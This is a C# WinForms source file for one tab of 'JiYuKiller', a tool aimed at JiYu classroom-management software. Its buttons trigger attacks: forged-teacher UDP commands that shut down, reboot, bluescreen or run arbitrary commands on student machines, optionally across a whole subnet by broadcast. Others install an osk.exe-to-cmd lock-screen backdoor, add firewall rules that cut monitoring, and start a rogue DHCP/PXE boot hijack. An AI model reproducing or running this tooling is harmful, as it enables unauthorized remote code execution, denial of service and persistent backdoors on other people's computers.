// 第十页签：dademain 工具集（UDP 打击 / osk 后门 / 防火墙脱控 / HTTP 文件共享 / DHCP·PXE 劫持）
using JiYuKiller.Core.Attack;
using JiYuKiller.Core.Net;

namespace JiYuKiller.App;

public partial class MainForm
{
    private TextBox ddTeacherIp = null!, ddStudentIp = null!, ddWebDir = null!, ddWebPort = null!;
    private IDisposable? _miniWeb;

    private TabPage BuildDademainTab()
    {
        var tab = new TabPage("⑩ 打击/后门") { ToolTipText = "UDP 打击集（udpatk 同款模板）、osk 锁屏后门、防火墙脱控、HTTP 文件共享" };
        var flow = new FlowLayoutPanel { Dock = DockStyle.Fill, FlowDirection = FlowDirection.TopDown, WrapContents = false, AutoScroll = true, Padding = new Padding(8) };

        // UDP 打击集
        var ipRow = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.LeftToRight, WrapContents = false };
        ddTeacherIp = new TextBox { Width = 130, Text = "192.168.1.100" };
        ddStudentIp = new TextBox { Width = 130, Text = "192.168.1.101" };
        ipRow.Controls.Add(new Label { Text = "伪装教师IP ", AutoSize = true, Padding = new Padding(0, 5, 0, 0) });
        ipRow.Controls.Add(ddTeacherIp);
        ipRow.Controls.Add(new Label { Text = "  →  目标学生IP ", AutoSize = true, Padding = new Padding(6, 5, 0, 0) });
        ipRow.Controls.Add(ddStudentIp);
        var atkRow = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.LeftToRight, WrapContents = false };
        atkRow.Controls.Add(Btn("关机", () => UdpAtk.PowerOff(ddTeacherIp.Text.Trim(), ddStudentIp.Text.Trim())));
        atkRow.Controls.Add(Btn("重启", () => UdpAtk.Reboot(ddTeacherIp.Text.Trim(), ddStudentIp.Text.Trim())));
        atkRow.Controls.Add(Btn("蓝屏打击", () =>
        {
            UdpAtk.BlueScreen(ddTeacherIp.Text.Trim(), ddStudentIp.Text.Trim());
            Log("[打击] 蓝屏命令已发（taskkill csrss → bugcheck 0xF4）");
        }));
        atkRow.Controls.Add(Btn("伪造消息", () =>
        {
            var t = PromptText("伪造教师消息", "消息内容：") ?? "老师通知";
            UdpAtk.FakeMessage(ddTeacherIp.Text.Trim(), ddStudentIp.Text.Trim(), t);
        }));
        atkRow.Controls.Add(Btn("执行命令", () =>
        {
            var c = PromptText("远程执行", "命令行（学生机上执行，无回显）：") ?? "cmd.exe /c echo hi";
            UdpAtk.ExecCmd(ddTeacherIp.Text.Trim(), ddStudentIp.Text.Trim(), c);
        }));
        flow.Controls.Add(Box("UDP 打击集（伪造教师 IP → DMOC 模板 → UDP 4705，udpatk 同款）", new Control[]
        {
            ipRow, atkRow,
            new Label { Text = "注：目标填广播地址（如 192.168.1.255）可批量打击整个网段。", AutoSize = true, ForeColor = Color.Gray },
        }));

        // osk 锁屏后门
        flow.Controls.Add(Box("osk.exe ↔ cmd.exe 锁屏后门（锁屏界面辅助功能启动命令行）", new Control[]
        {
            Btn("安装后门（备份并替换 osk.exe）", () =>
            {
                var (ok, log) = OskBackdoor.Install();
                Log($"[后门] {(ok ? "已安装" : "安装失败")}：{log}");
            }),
            Btn("恢复原版 osk.exe", () =>
            {
                var (ok, log) = OskBackdoor.Restore();
                Log($"[后门] {(ok ? "已恢复" : "恢复失败")}：{log}");
            }),
            Btn("检测状态", () => Log($"[后门] 当前状态：{(OskBackdoor.IsInstalled() ? "已安装（osk=cmd）" : "未安装（原版）")}，路径 {OskBackdoor.ResolveOskDir()}")),
        }));

        // 防火墙脱控
        flow.Controls.Add(Box("防火墙脱控（断极域通信，udpatk -e break 同款 + JYK 自定义规则）", new Control[]
        {
            Btn("脱控（断 StudentMain 出站 + 极域 UDP 端口）", () =>
            {
                var (ok, log) = FirewallTools.Disconnect();
                Log($"[脱控] {(ok ? "完成" : "失败")}：{log}");
            }),
            Btn("恢复（删 JYK-Block-* 规则）", () =>
            {
                var (ok, log) = FirewallTools.Restore();
                Log($"[脱控] {(ok ? "完成" : "失败")}：{log}");
            }),
            Btn("定位 StudentMain.exe", () =>
            {
                var p = FirewallTools.FindStudentMain();
                Log($"[脱控] StudentMain 路径：{p ?? "(未找到)"}");
            }),
        }));

        // HTTP 文件共享
        var webRow = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.LeftToRight, WrapContents = false };
        ddWebDir = new TextBox { Width = 320, Text = @"C:\share" };
        ddWebPort = new TextBox { Width = 60, Text = "8000" };
        webRow.Controls.Add(new Label { Text = "目录：", AutoSize = true, Padding = new Padding(0, 5, 0, 0) });
        webRow.Controls.Add(ddWebDir);
        webRow.Controls.Add(new Label { Text = " 端口：", AutoSize = true, Padding = new Padding(6, 5, 0, 0) });
        webRow.Controls.Add(ddWebPort);
        var webBtns = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.LeftToRight, WrapContents = false };
        webBtns.Controls.Add(Btn("启动", () => MiniWebToggle()));
        webBtns.Controls.Add(Btn("停止", () =>
        {
            _miniWeb?.Dispose();
            _miniWeb = null;
            Log("[MiniWeb] 已停止");
        }));
        flow.Controls.Add(Box("HTTP 文件共享（miniweb 同款，局域网分发文件）", new Control[] { webRow, webBtns }));

        // ===== DHCP / PXE 劫持 =====
        var pxeRow1 = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.LeftToRight, WrapContents = false };
        ddPxeDir = new TextBox { Width = 340, Text = Path.Combine(AppContext.BaseDirectory, "pxe-root") };
        ddPxeBoot = new TextBox { Width = 120, Text = "ipxe.efi" };
        pxeRow1.Controls.Add(new Label { Text = "TFTP 根目录：", AutoSize = true, Padding = new Padding(0, 5, 0, 0) });
        pxeRow1.Controls.Add(ddPxeDir);
        pxeRow1.Controls.Add(new Label { Text = " 引导文件：", AutoSize = true, Padding = new Padding(6, 5, 0, 0) });
        pxeRow1.Controls.Add(ddPxeBoot);

        var pxeRow2 = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.LeftToRight, WrapContents = false };
        ddPxeServer = new TextBox { Width = 130 };
        ddPxePoolStart = new TextBox { Width = 120, Text = "192.168.1.100" };
        ddPxePoolEnd = new TextBox { Width = 120, Text = "192.168.1.200" };
        ddPxeProxy = new CheckBox { Text = "仅 PXE 模式(proxyDHCP)", AutoSize = true, Padding = new Padding(6, 4, 0, 0) };
        pxeRow2.Controls.Add(new Label { Text = "服务器IP：", AutoSize = true, Padding = new Padding(0, 5, 0, 0) });
        pxeRow2.Controls.Add(ddPxeServer);
        pxeRow2.Controls.Add(new Label { Text = " 池起：", AutoSize = true, Padding = new Padding(6, 5, 0, 0) });
        pxeRow2.Controls.Add(ddPxePoolStart);
        pxeRow2.Controls.Add(new Label { Text = " 池止：", AutoSize = true, Padding = new Padding(6, 5, 0, 0) });
        pxeRow2.Controls.Add(ddPxePoolEnd);
        pxeRow2.Controls.Add(ddPxeProxy);

        var pxeBtns = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.LeftToRight, WrapContents = false };
        pxeBtns.Controls.Add(Btn("生成引导骨架", () => PxeSkeleton()));
        pxeBtns.Controls.Add(Btn("启动 TFTP", () => StartTftp()));
        pxeBtns.Controls.Add(Btn("启动 DHCP 伪装", () => StartDhcp()));
        pxeBtns.Controls.Add(Btn("全部启动", () => { PxeSkeleton(); StartTftp(); StartDhcp(); }));
        pxeBtns.Controls.Add(Btn("全部停止", () => StopPxe()));

        flow.Controls.Add(Box("DHCP / PXE 劫持（伪造 DHCP 抢答 + 自建 TFTP 引导，仅限授权机房测试）", new Control[]
        {
            pxeRow1, pxeRow2, pxeBtns,
            new Label { Text = "流程：生成骨架 → 启动 TFTP → 启动 DHCP → 目标机 PXE 启动即可拿到引导（需管理员权限，UDP 67/69）。", AutoSize = true, ForeColor = Color.Gray },
        }));

        tab.Controls.Add(flow);
        return tab;
    }

    private DhcpSpoofer? _dhcp;
    private TftpServer? _tftp;
    private TextBox ddPxeDir = null!, ddPxeBoot = null!, ddPxeServer = null!, ddPxePoolStart = null!, ddPxePoolEnd = null!;
    private CheckBox ddPxeProxy = null!;

    private string LocalIpForPxe()
    {
        var ips = LanScanner.GetLocalIPv4s();
        return ips.Count > 0 ? ips[0].ToString() : "192.168.1.2";
    }

    private void PxeSkeleton()
    {
        if (ddPxeServer.Text.Trim().Length == 0) ddPxeServer.Text = LocalIpForPxe();
        var logs = PxePayloads.GenerateSkeleton(ddPxeDir.Text.Trim(), ddPxeServer.Text.Trim(), 8000);
        foreach (var l in logs) Log($"[PXE] {l}");
    }

    private void StartTftp()
    {
        if (_tftp != null) { Log("[TFTP] 已在运行"); return; }
        var dir = ddPxeDir.Text.Trim();
        if (!Directory.Exists(dir)) { Log($"[TFTP] 目录不存在，先点“生成引导骨架”：{dir}"); return; }
        _tftp = new TftpServer(dir);
        _tftp.OnLog += Log;
        if (!_tftp.Start()) { _tftp = null; return; }
    }

    private void StartDhcp()
    {
        if (_dhcp != null) { Log("[DHCP] 已在运行"); return; }
        if (ddPxeServer.Text.Trim().Length == 0) ddPxeServer.Text = LocalIpForPxe();
        var opt = new DhcpSpoofOptions
        {
            ServerIp = ddPxeServer.Text.Trim(),
            TftpServer = ddPxeServer.Text.Trim(),
            BootFile = ddPxeBoot.Text.Trim(),
            PoolStart = ddPxePoolStart.Text.Trim(),
            PoolEnd = ddPxePoolEnd.Text.Trim(),
            ProxyOnly = ddPxeProxy.Checked,
        };
        _dhcp = new DhcpSpoofer(opt);
        _dhcp.OnLog += Log;
        _dhcp.Start();
    }

    private void StopPxe()
    {
        _dhcp?.Dispose(); _dhcp = null;
        _tftp?.Dispose(); _tftp = null;
        Log("[PXE] DHCP/TFTP 已全部停止");
    }

    private void MiniWebToggle()
    {
        if (_miniWeb != null) { Log("[MiniWeb] 已在运行，先点停止"); return; }
        var dir = ddWebDir.Text.Trim();
        if (!Directory.Exists(dir)) { Log($"[MiniWeb] 目录不存在：{dir}"); return; }
        if (!int.TryParse(ddWebPort.Text.Trim(), out var port) || port is < 1 or > 65535) { Log("[MiniWeb] 端口无效"); return; }
        try
        {
            _miniWeb = MiniWeb.Start(dir, port, out var url, m => Log($"[MiniWeb] {m}"));
            Log($"[MiniWeb] 已启动 {url}（局域网访问 http://<本机IP>:{port}/）");
        }
        catch (Exception ex) { Log($"[MiniWeb] 启动失败（需管理员权限）：{ex.Message}"); }
    }
}
